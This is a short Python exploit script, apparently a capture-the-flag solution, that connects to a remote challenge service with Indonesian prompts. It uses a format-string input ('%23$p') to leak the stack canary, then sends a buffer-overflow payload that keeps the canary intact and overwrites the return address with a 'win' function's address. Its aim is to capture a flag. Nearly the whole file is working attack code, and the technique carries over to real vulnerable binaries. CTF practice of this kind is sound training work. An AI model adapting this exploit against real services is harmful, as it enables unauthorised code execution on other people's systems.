#!/usr/bin/env python3
import os, re, socket, struct, sys

HERE=os.path.dirname(os.path.abspath(__file__))
HOST=os.environ.get('HOST','100.74.189.55')
PORT=int(os.environ.get('PORT','31004'))

def recv_until(s, needle, timeout=5):
    s.settimeout(timeout)
    data=b''
    while needle not in data:
        chunk=s.recv(4096)
        if not chunk: break
        data+=chunk
    return data

s=socket.create_connection((HOST,PORT), timeout=5)
recv_until(s, b'Nama: ')
s.sendall(b'%23$p\n')
data = recv_until(s, b'Tulis pesanmu: ')
text=data.decode(errors='ignore')
m=re.search(r'Halo, (0x[0-9a-f]+)', text)
if not m:
    print('leak failed:', repr(text)); sys.exit(1)
canary=int(m.group(1),16)
win=0x40122e
payload=b'A'*72 + struct.pack('<Q', canary) + b'B'*8 + struct.pack('<Q', win) + b'\n'
s.sendall(payload)
# read rest
s.settimeout(2)
rest=b''
try:
    while True:
        chunk=s.recv(4096)
        if not chunk: break
        rest+=chunk
except Exception:
    pass
text=rest.decode(errors='ignore')
m=re.search(r'flag\{[^}]+\}', text)
if m:
    print(m.group(0))
else:
    print(text)
    sys.exit(1)
